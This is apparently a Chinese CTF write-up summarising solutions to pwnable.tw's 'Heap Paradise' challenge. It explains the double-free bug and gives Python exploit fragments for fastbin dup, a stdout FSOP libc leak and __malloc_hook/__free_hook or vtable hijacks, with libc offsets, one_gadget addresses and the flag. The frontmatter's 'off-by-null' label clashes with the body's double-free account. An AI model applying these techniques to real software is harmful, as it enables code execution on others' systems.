---
tags:
  - off-by-null
  - fastbin-dup
  - io-file-exploit
platform: pwnable.tw
points: 350
arch: x86-64
libc: glibc-2.23
relro: full
canary: yes
nx: yes
pie: yes
references:
  - https://pwnable.tw/challenge/
description: "一个 off-by-null 单字节溢出可在没有 show 功能的情况下实现 fastbin 合并与重复分配，并通过 _IO_2_1_stdout_ 泄漏 libc。"
proof-of-concept: no
---

# Heap Paradise — pwnable.tw (350 分)

[← 返回 pwnable.tw 题目索引](README.md)

> `nc chall.pwnable.tw 10308`
>
> Flag: `FLAG{W3lc0m3_2_h3ap_p4radis3}`

## 题目概览

一个极简的堆菜单二进制（x86-64、Full RELRO、PIE、NX、Canary、FORTIFY），基于 glibc 2.23（无 tcache）编译。菜单只提供 Allocate、Free 和 Exit —— **没有 view/print 功能**。所有分配的大小都限制在 `size <= 0x78` 以内，把一切都限制在 fastbin 范围内。全局指针数组 `ptr[16]` 位于 `.bss` 中，最多保存 16 个分配（槽位释放后不会复用）。

```bash
checksec:
  Arch:     amd64-64-little
  RELRO:    Full RELRO         # GOT not writable
  Stack:    Canary found
  NX:       NX enabled
  PIE:      PIE enabled
  FORTIFY:  Enabled
```

## 漏洞

### V1 — Use-After-Free / Double-Free（主要漏洞，可利用）

**根因：** `Free` 函数调用 `free(ptr[index])`，但**从未将 `ptr[index]` 置为 NULL**。由于槽位从不清理，同一索引可以被多次释放，且已释放的指针仍可被访问以实现重新分配重叠。

```c
void Free() {
    long index = get_long();
    if (index <= 15)
        free(ptr[index]);     // ptr[index] NOT cleared → UAF + double-free
}
```

**影响：** 经典的 fastbin double-free 原语。可实现 fastbin 重复分配（A→B→A 环），进而导致分配重叠以及任意 fastbin fd 指针破坏。

### V2 — 有符号索引检查（次要，未被利用）

free 的索引检查在带符号 long 上使用 `index <= 15`。理论上负索引可以释放任意 BSS 指针，但没有任何解法使用这一点，因为该指针数组位于可写 BSS 的起始处，其前面没有有用的内容。

## 关键约束

| 约束 | 影响 |
|-----------|--------|
| `size <= 0x78` | 所有 chunk 都是 fastbin 尺寸（最大 chunk `0x80`）。无法直接获得 unsorted bin 的 libc 指针。 |
| 无 view/print | 无法通过菜单读取堆内容。必须使用侧信道（FSOP stdout 泄漏）。 |
| 16 个槽位限制 | 槽位在分配时被消耗，永不回收。整个 exploit 必须在总共 16 次分配内完成。 |
| Full RELRO | GOT 只读。必须使用基于 hook（`__malloc_hook` / `__free_hook`）或 FSOP 的攻击。 |

## 利用路径

所有解法都遵循三阶段结构：(1) 把一个 libc 指针放到堆上，(2) 泄漏 libc，(3) 劫持控制流。它们的区别在于泄漏技术和最终目标。

---

### 路径 A — Fastbin Dup → 伪造 unsorted chunk → stdout FSOP 泄漏 → 覆盖 `__malloc_hook`

**使用者：** 约 90% 的解法（81、138、216、378、564、821、1177、2796、5378、7905、8153、9448、13204、17704、22310、26250、31599、34817、40311 以及 exp.py）

**阶段 1 —— 在堆上放置 libc 指针：**

1. **Fastbin dup**（double-free A→B→A）以获得重叠的 chunk。通过把部分堆地址写为 `fd` 指针，分配到一个与其他 chunk 重叠的 chunk，从而控制相邻 chunk 的 size 字段。

2. **伪造一个 chunk**，在重叠区域中令 `size >= 0x80`（通常为 `0xa1` 或 `0x91`）。该大小高于 fastbin 最大值，因此释放它时会被送入 **unsorted bin**。

3. **释放伪造的 chunk** → glibc 会把 `main_arena+0x58`（一个 libc 地址）写入堆上该 chunk 的 `fd`/`bk` 字段。

```python
# Typical Phase 1 pattern:
alloc(0x68, b'f'*0x10 + p64(0) + p64(0x71))        # 0 — embed fake chunk header
alloc(0x68, b'a'*0x10 + p64(0) + p64(0x31) + ...)   # 1 — embed fake next-chunk
free(0); free(1); free(0)                             # fastbin dup: 0→1→0
alloc(0x68, b'\x20')                                  # redirect fd to heap+0x20
alloc(0x68, b'\0'); alloc(0x68, b'\0')                # consume chain
alloc(0x68, b'\0')                                    # land on fake chunk at heap+0x20
free(0)
alloc(0x68, b'd'*0x10 + p64(0) + p64(0xa1))          # overwrite fake chunk size → 0xa1
free(5)                                               # → unsorted bin → libc ptr on heap
```

**阶段 2 —— 通过破坏 `_IO_2_1_stdout_` 泄漏 libc（FSOP）：**

4. unsorted bin 的剩余部分（分裂后）或被释放的 chunk 本身，其 `main_arena` 指针位于 `fd` 字段中。再次使用 fastbin dup，**部分覆盖**（2 字节）该 `fd` 指针，将其重定向到 `_IO_2_1_stdout_ - 0x43`。

5. 在 `stdout - 0x43` 处，偏移 `+0x8` 的字节是 `0x7f`（来自相邻的 libc 数据），这能通过 glibc 2.23 对 `0x70` bin 的 fastbin size 检查。

6. 分配到 `stdout - 0x33` 并覆盖 `_IO_FILE` 结构体：
   - `_flags = 0xfbad1800`（或 `0xfbad3887`）—— 设置 `_IO_CURRENTLY_PUTTING | _IO_IS_APPENDING`
   - 清空 `_IO_read_*` 指针
   - 将 `_IO_write_base` 的低字节设为 `0x00` 或 `0x80` —— 确保 `_IO_write_base < _IO_write_ptr`

7. 下一次 `puts()` 调用会刷新 `[_IO_write_base, _IO_write_ptr)`，**泄漏 libc 指针**，内容来自 stdout 内部缓冲区（通常是 `_IO_2_1_stdin_` 地址）。

```python
# Partial overwrite: only low 2 bytes known, bits 12-15 are guessed → 1/16 probability
low2 = p16((_IO_2_1_stdout_ - 0x43) & 0xFFFF)  # e.g., 0x25dd or 0x45dd
alloc(0x68, padding + p64(0x71) + low2)           # partial overwrite fd
alloc(0x68, b'\0')                                 # consume
alloc(0x68, b'\0'*3 + p64(0)*6 + p64(0xfbad1800) + p64(0)*3 + b'\x00')  # corrupt stdout
# → next puts() leaks libc
```

**阶段 3 —— 用 one_gadget 覆盖 `__malloc_hook`：**

8. 已知完整 libc 基址后，做最后一次 fastbin dup。设置 `fd = __malloc_hook - 0x23`（此处偏移 `+0x8` 处为字节 `0x7f`，来自 `main_arena` 数据 → 通过 fastbin size 检查）。

9. 分配到 `__malloc_hook - 0x13`，写入 `0x13` 字节 padding + `p64(one_gadget)` 以覆盖 `__malloc_hook`。

10. 触发 `malloc()`（发送菜单选项 "1" + 任意大小）→ `__malloc_hook` 生效 → `execve("/bin/sh")` → shell。

```python
alloc(0x68, p64(__malloc_hook - 0x23))             # poison fastbin fd
alloc(0x68, b'\0')                                  # consume
alloc(0x68, b'\0')                                  # consume
alloc(0x68, b'\0'*0x13 + p64(one_gadget))           # overwrite __malloc_hook
# trigger:
sendline("1"); sendline("8")                        # malloc() → one_gadget → shell
```

**可靠性：** 阶段 2 的部分覆盖需要猜测 ASLR 的 1 个 nibble（libc 基址的第 12-15 位）。每次连接的成功率为 **1/16**（约 6.25%）。解法通常把 exploit 包在重试循环里。

---

### 路径 B — 通过 `_IO_2_1_stderr_` vtable 劫持实现 FSOP（无需泄漏）

**使用者：** 解法 2311

该方法不做 libc 泄漏再二次 fastbin 攻击，而是执行**两次**部分覆盖 fastbin 攻击（每次成功率各为 1/16，因此总体约 1/256）：

1. 第一次 fastbin 攻击瞄准 `_IO_2_1_stderr_`，把其 `_flags` 覆盖为 `";sh\0"`，并部分覆盖 `_IO_write_base` 使其指向 `system`。

2. 第二次 fastbin 攻击瞄准 `stderr` 的中部，部分覆盖 **vtable 指针**，使其指向构造出的 `system` 地址。

3. 触发 `_IO_flush_all_lockp`（通过故意触发 double-free abort）。刷新代码会调用 `stderr->vtable->__overflow(stderr)`，解析为 `system(stderr)`，而由于 `stderr->_flags` 以 `";sh\0"` 开头，shell 命令得以执行。

**可靠性：** 每次连接约 1/256（两次独立的 1/16 猜测）。比路径 A 慢得多，但完全不需要泄漏。

---

### 路径 C — 通过 `__free_hook` 覆盖 stdout vtable

**使用者：** 解法 331、378、564、821

这种变体在通过 stdout FSOP 泄漏 libc 后（与路径 A 阶段 2 相同），exploit 会：

1. 使用 fastbin dup 分配到 `_IO_2_1_stdout_` 的 vtable 区域附近。
2. 覆盖 vtable 指针或 `__overflow` 表项，使其指向 `system`。
3. 触发输出（例如通过菜单提示），从而经由被破坏的 vtable 调用 → `system("/bin/sh")` 或 `system(stdout)`，其中 `_flags` 包含 `";sh"`。

替代收尾：一些解法针对 `__free_hook` 而非 `__malloc_hook`：

```python
# unsorted bin attack to write main_arena near __free_hook → create fake fastbin chunk
alloc(0x78, p64(0)*11 + p64(0x71) + p64(__free_hook - 0x33))
alloc(0x68, b"/bin/sh\x00")           # this chunk's content = "/bin/sh"
alloc(0x68, padding + p64(system))     # overwrite __free_hook
free(idx_of_binsh_chunk)              # free("/bin/sh") → system("/bin/sh")
```

---

### 路径 D — Double-Free Abort 触发 `__malloc_hook`

**使用者：** 解法 17704、31599、34817

在用 one_gadget 覆盖 `__malloc_hook` 后，不发送普通的 malloc 菜单选项，而是触发一次**故意的 double-free**。glibc 的 abort 处理程序内部会调用 `malloc()`（用于格式化错误信息），从而触发 `__malloc_hook` → one_gadget → shell。

```python
# After __malloc_hook = one_gadget:
free(0); free(0)   # double-free → abort → malloc() internally → __malloc_hook → shell
```

## 利用原语汇总

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| Double-free（fastbin dup） | V1：UAF / 未清空指针 | 确定性 |
| 堆重叠 / chunk 伪造 | Fastbin dup + 部分 fd 写入 | 确定性 |
| 伪造 unsorted bin chunk | 重叠 → 写入 size ≥ 0x80 → free | 确定性 |
| 堆上的 libc 指针 | Unsorted bin 释放写入 main_arena | 确定性 |
| stdout FSOP 泄漏 | 部分覆盖 fd → stdout-0x43 | 1/16（nibble 猜测） |
| 覆盖 `__malloc_hook` | Fastbin dup → malloc_hook-0x23 (0x7f) | 泄漏后确定性 |
| 代码执行 | 通过 `__malloc_hook` 的 one_gadget，或通过 `system`（经由 `__free_hook`） | 覆盖后确定性 |

## 偏移（pwnable.tw `libc_64.so.6`，glibc 2.23）

```python
_IO_2_1_stdout_ = 0x3c4620
_IO_2_1_stdin_  = 0x3c38e0
_IO_2_1_stderr_ = 0x3c4540
__malloc_hook   = 0x3c3b10    # main_arena = __malloc_hook + 0x10
__free_hook     = 0x3c57a8
system          = 0x45390
one_gadgets     = [0x45216, 0x4526a, 0xef6c4, 0xf0567]
```

## 解法 write-up

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `81.md` | A | Fastbin dup → unsorted → stdout FSOP → `__malloc_hook` | 干净精简的 exploit |
| `138.md` | A | Ruby exploit；相同的三阶段思路 | 用 `_IO_2_1_stderr_+157` 作为伪造 chunk |
| `216.md` | A | Fastbin dup → stdout FSOP → `__malloc_hook` | 标准模式 |
| `331.md` | C | stdout FSOP → vtable 覆盖 → `system` | 劫持 stdout vtable 而非 hook |
| `378.md` | C | stdout vtable + FSOP → 通过 vtable 调用 `system` | 把 `";sh"` 放入 `_flags` |
| `564.md` | A+C | stdout FSOP → vtable 覆盖 + one_gadget | 两阶段的 vtable/hook 思路 |
| `821.md` | A+C | stdout FSOP → 通过 unsorted bin attack 攻击 `__free_hook` | 用 unsorted bin attack 处理 `__free_hook` |
| `1177.md` | A | Fastbin dup → stdout FSOP → `__malloc_hook` | 本地进程 exploit |
| `2311.md` | B | **无需泄漏**：双重部分覆盖 → stderr vtable → `_IO_flush_all_lockp` | 约 1/256 爆破；无需 libc 泄漏 |
| `2796.md` | A | 标准三阶段 | 简洁实现 |
| `5378.md` | A | stdout FSOP → `__malloc_hook` | 已确认 `FLAG{W3lc0m3_2_h3ap_p4radis3}` |
| `7905.md` | A | 详细的中文 write-up；完整阶段拆分 | 最佳教学型 write-up |
| `8153.md` | A | 中文 write-up；清晰的重叠分析 | 指出了有符号索引 bug |
| `9448.md` | A | 带重试循环的标准思路 | 清晰的堆布局示意图 |
| `13204.md` | A | 带 retry 装饰器的极简 exploit | 用 `0x3c3aed` 作为 `__malloc_hook` 伪造 chunk |
| `17704.md` | A+D | stdout FSOP → `__malloc_hook` → double-free abort 触发 | 用 abort 路径触发 |
| `22310.md` | A | 带爆破的标准三阶段 | 使用 `0x45dd` 部分覆盖 |
| `26250.md` | A | 标准三阶段 | 详细的堆布局注释 |
| `31599.md` | A+D | stdout FSOP → `__malloc_hook` → double-free abort | 注释中有堆示意图 |
| `34817.md` | A | “fake unsortedbin, angelboy's leak, hijack malloc hooks” | 干净利落的最终 exploit |
| `40311.md` | A | 标准三阶段；干净的 Python3 | 重试循环，简洁 |

## 文件

| 文件 | 说明 |
|------|-------------|
| `exp.py` | 可用的 exploit 脚本（自包含，无 pwntools 依赖） |
| `desc.txt` | 题目描述 |
| `solution/*.md` | 社区 write-up（71 篇解法） |
